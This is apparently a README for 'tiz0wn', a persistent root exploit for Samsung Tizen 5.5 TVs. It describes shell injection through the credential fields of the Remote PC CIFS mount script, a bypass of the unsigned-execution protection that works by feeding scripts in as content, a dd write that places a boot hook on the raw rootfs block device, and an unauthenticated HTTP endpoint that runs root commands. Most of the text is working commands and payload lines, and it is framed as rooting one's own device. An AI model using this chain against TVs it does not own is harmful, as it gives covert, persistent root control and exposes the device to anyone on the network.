# tiz0wn root for Tizen 5.5

Persistent root on Samsung Tizen 5.5 TVs with a lightweight HTTP bridge
for remote command execution.

The root chain uses the Remote PC / CIFS credential injection in
`mount.smb.sh` to get initial code execution, writes a boot hook to the
rootfs at a known block offset, and starts a shell-based job queue agent
on every boot. A standalone Node.js HTTP server (`httpd.js`) exposes the
agent over the network on port 9090.

---

## Tested hardware

| | |
|---|---|
| Model | UE55TU8005KXXC |
| Platform | NikeL (Tizen 5.5) |
| Firmware | T-NKLDEUC-2743.0 |
| Kernel | Linux 4.1.10 armv7l |
| Node.js | v4.4.3 |
| Partition scheme | A/B (p18/p19), active: p18 |
| UEP | Armed — blocks all unsigned binary execution |
| dm-verity | Not in use (block devices writable) |

---

## Root chain step by step

### Step 1 — Initial code execution via Remote PC (CIFS)

Samsung's Remote PC feature uses `/mount.smb.sh` to mount a CIFS share.
The script builds a mount command from user-supplied credentials and passes
it through `bash -c "$UTIL $UTIL_OPT"` without sanitization.

Injecting shell metacharacters in the credential fields gives arbitrary
command execution as `uid=0`. One network trigger from a machine on the
same LAN is enough — no USB, no kernel exploit, no hardware mod.

The injected payload writes the boot hook and agent files to `/opt`
(persistent storage, mmcblk0p21, read-write).

### Step 2 — Dealing with UEP

Unsigned Execution Prevention (UEP) blocks **all** unsigned binary
execution regardless of privilege level. Even as `uid=0`:

```
cp /bin/sh /tmp/mysh && chmod +x /tmp/mysh && /tmp/mysh   # → EPERM
```

The verdict is per-inode, not per-path. Renaming or moving does not help.

**Bypass**: content invocation. The kernel handler only inspects `execve`
and `PROT_EXEC` mmap requests. These two patterns are never checked:

```sh
sh -c "$(cat /path/to/script)"    # subshell reads file content as string
sh < /path/to/script              # stdin redirection
```

Every component in this chain — boot hook, agent, httpd, every job — uses
content invocation exclusively.

### Step 3 — Boot persistence

The rootfs on p18 is a compressed VDFS4 image (zlib-packed, read-only).
Direct file writes are impossible. But one carrier file sits
**uncompressed** at a known block offset:

| | |
|---|---|
| Carrier file | `/etc/profile.d/bash_prompt_custom.sh` |
| File size | 776 bytes |
| Block offset on p18 | 1376472 |
| Byte offset | 704753664 (1376472 × 512) |

The offset is derived from the official `platform.img` for this firmware
family. No runtime scanning or brute-force search.

**Writing the hook:**

A patched copy of the 776-byte carrier file is prepared with this line
prepended:

```sh
[ -f /opt/usr/share/tvroot/enable ]&&[ -z "$TIZ0WN_R" ]&&{ TIZ0WN_R=1;sh -c "$(cat /opt/usr/share/tvroot/boot)";};
```

Then written directly to the raw block device:

```sh
dd if=/opt/usr/share/tvroot/patch.bin of=/dev/mmcblk0p18 \
   bs=512 seek=1376472 conv=notrunc
```

The VDFS4 driver does not know the content changed — it serves the new
bytes verbatim at the next boot.

**Boot chain:**

```
tizen-system-env.service (uid=0)
  → source /etc/profile
    → for f in /etc/profile.d/*.sh; do source "$f"; done
      → bash_prompt_custom.sh → tiz0wn hook fires
```

The `$TIZ0WN_R` variable guard prevents double execution (the service runs
two `ExecStart` lines separated by `env -i` which wipes all variables).

If the flag file `/opt/usr/share/tvroot/enable` does not exist, the hook
is a no-op. The original carrier bytes are backed up in
`/opt/usr/share/tvroot/carrier_backup.b64` before any modification.

### Step 4 — The tiz0wn agent

A shell-based job queue running as root on persistent storage:

```
/opt/usr/share/tvroot/
├── enable              # flag file — hook checks this before starting
├── boot                # boot script: creates dirs, starts agent + httpd
├── agent               # the agent (~270 lines of shell)
├── agent.pid           # running PID + start timestamp
├── agent.log           # agent log
├── httpd.js            # HTTP bridge (port 9090)
├── httpd.pid           # httpd PID
├── carrier_backup.b64  # backup of original p18 carrier blocks
└── cmd/
    ├── in/             # 0777 — drop .sh job files here
    ├── run/            # job moves here during execution
    └── out/            # results: .txt (stdout) + .done (marker)
```

**Job lifecycle:**

1. A `.sh` file is dropped into `cmd/in/`
2. The agent atomically renames it into `cmd/run/`
3. Executes via `sh -c "$(cat job)"` (content invocation)
4. Writes stdout to `cmd/out/<name>.txt` with framing:
   ```
   <<<TIZ0WN <name> start uptime=<n> uid=<n>
   <command output>
   <<<TIZ0WN <name> end rc=<exit_code>
   ```
5. Writes an empty `cmd/out/<name>.done` marker file

The agent also handles per-job timeouts, PID tracking, orphan recovery on
restart, and interrupted-job quarantine (`.sh.interrupted` + `rc=137`).

### Step 5 — The HTTP bridge (httpd.js)

A standalone Node.js HTTP server (ES5, no dependencies) that exposes the
tiz0wn agent over the network. Runs on port 9090 and starts at boot from
the same `boot` script as the agent.

Started via content invocation: `node < /opt/usr/share/tvroot/httpd.js &`

**Endpoints:**

| Method | Path | Description |
|---|---|---|
| `POST` | `/exec` | Execute a root command: `{"cmd":"...", "timeout":30000}` |
| `GET` | `/status` | Agent state, PID, uptime |
| `GET` | `/health` | `{"ok":true}` when agent is running, 503 otherwise |

**Example:**

```sh
# Execute a command as root
curl -s -X POST http://<TV>:9090/exec \
  -H 'Content-Type: application/json' \
  -d '{"cmd":"id && uname -a"}'

# Check status
curl -s http://<TV>:9090/status
```

The server strips the `<<<TIZ0WN` framing from agent output and returns
clean JSON: `{"ok":true, "exit_code":0, "output":"uid=0(root) ..."}`.

CORS headers are included so web apps running on the TV can call the API
directly.

---

## What survives what

| Event | Root (boot hook + agent) | httpd.js |
|---|---|---|
| TV reboot | survives | survives (started by boot script) |
| TV standby / wake | survives | survives |
| Factory reset | lost | lost |
| Firmware update | depends on A/B slot | lost with /opt wipe |

---

## Files

| File | Description |
|---|---|
| `httpd.js` | HTTP bridge — runs on the TV, port 9090 |
| `deploy-httpd.sh` | Deploys httpd.js to the TV and hooks it into boot |
| `vetro_fallback.js` | Vetro bridge (optional, only if using Vetro) |
| `repatch.sh` | Re-applies the Vetro bridge after a Vetro update |
| `README.md` | This file |

---

## Deploying the HTTP bridge

### Using tiz0wn job.sh (recommended)

Clone [tiz0wn](https://github.com/sebastianspicker/tiz0wn) and use
`live/job.sh` to submit jobs directly to the agent running on the TV:

```sh
git clone https://github.com/sebastianspicker/tiz0wn
cd tiz0wn/exploits/tiz0wn-root

# Serve httpd.js from the bridge repo
python3 -m http.server 9876 --directory /path/to/tiz0wn-vetro-bridge &

# 1. Patch agent output permissions (once, persists on /opt)
TV_HOST='<TV_IP>' HOST_IP='<HOST_IP>' live/job.sh perm1 <<'EOF'
sed -i 's/chmod 0600/chmod 0666/g' /opt/usr/share/tvroot/agent
echo PATCHED
EOF

# 2. Download httpd.js to the TV
TV_HOST='<TV_IP>' HOST_IP='<HOST_IP>' live/job.sh deploy1 <<'EOF'
curl -s http://<HOST_IP>:9876/httpd.js -o /opt/usr/share/tvroot/httpd.js
wc -c /opt/usr/share/tvroot/httpd.js
EOF

# 3. Hook into boot and start
TV_HOST='<TV_IP>' HOST_IP='<HOST_IP>' live/job.sh deploy2 <<'EOF'
grep -q httpd /opt/usr/share/tvroot/boot || echo 'node < /opt/usr/share/tvroot/httpd.js &' >> /opt/usr/share/tvroot/boot
node < /opt/usr/share/tvroot/httpd.js &
sleep 2
cat /opt/usr/share/tvroot/httpd.pid
EOF

# 4. Stop the HTTP server
kill %1
```

Verify:

```sh
curl -s http://<TV_IP>:9090/health
# → {"ok":true}
```

### Re-deploy (httpd already running)

Once the httpd is running, `deploy-httpd.sh` can update it without
tiz0wn tools:

```sh
./deploy-httpd.sh <TV_IP>
```

The script detects the running httpd on :9090 and uses it to transfer
the new version and restart.

---

## Verifying

```sh
TV=<TV_IP>

# Health check
curl -s "http://$TV:9090/health"
# → {"ok":true}

# Status
curl -s "http://$TV:9090/status"
# → {"agent":true, "pid":"...", "uptime":..., "port":9090}

# Root command
curl -s -X POST "http://$TV:9090/exec" \
  -H 'Content-Type: application/json' \
  -d '{"cmd":"id && uname -a"}'
# → {"ok":true, "exit_code":0, "output":"uid=0(root) gid=0(root) ..."}
```

---

## Troubleshooting

### SDB cannot push files to the TV

SDB blocks pushes to most paths on Tizen 5.5. Use HTTP transfer:

```sh
# On the host
python3 -m http.server 9876 &

# On the TV (via any exec method)
curl -s http://<host_ip>:9876/file -o /tmp/file
```

### UEP blocks script execution

```sh
sh /tmp/script.sh                   # BLOCKED — UEP checks execve
sh -c "$(cat /tmp/script.sh)"       # OK — content invocation
sh < /tmp/script.sh                 # OK — stdin redirection
```

### Agent output is empty

The agent writes output as 0600. Other processes cannot read it:

```sh
sed -i 's/chmod 0600/chmod 0666/g' /opt/usr/share/tvroot/agent
# Restart the agent after patching
```

### TV unresponsive after standby

The TV drops network during deep standby. Wait for full wake, then:

```sh
sdb kill-server
sdb connect <TV_IP>:26101
```

---

## Removing root

```sh
TV=<TV_IP>

# 1. Disable the agent (no longer starts at boot)
curl -s -X POST "http://$TV:9090/exec" \
  -H 'Content-Type: application/json' \
  -d '{"cmd":"rm -f /opt/usr/share/tvroot/enable"}'

# 2. Restore the original carrier on p18
curl -s -X POST "http://$TV:9090/exec" \
  -H 'Content-Type: application/json' \
  -d '{"cmd":"base64 -d /opt/usr/share/tvroot/carrier_backup.b64 | dd of=/dev/mmcblk0p18 bs=512 seek=1376472 conv=notrunc && sync && echo RESTORED"}'

# 3. Reboot — the TV is stock again
```

---

## Security notes

- `cmd/in/` is mode 0777. Any process that can write to it runs commands
  as root.
- Output files at 0666 are world-readable. Job output may contain
  sensitive data.
- `httpd.js` listens on `0.0.0.0:9090` with no authentication. Any device
  on the same network can execute root commands. Keep the TV on an
  isolated VLAN or behind a firewall.
- The rootfs patch is irreversible without the backup in
  `/opt/usr/share/tvroot/carrier_backup.b64`.
- A firmware update may switch A/B slots. The boot hook is on one
  partition only — if the slot changes, root is lost but the TV is not
  bricked.

---

## License

MIT
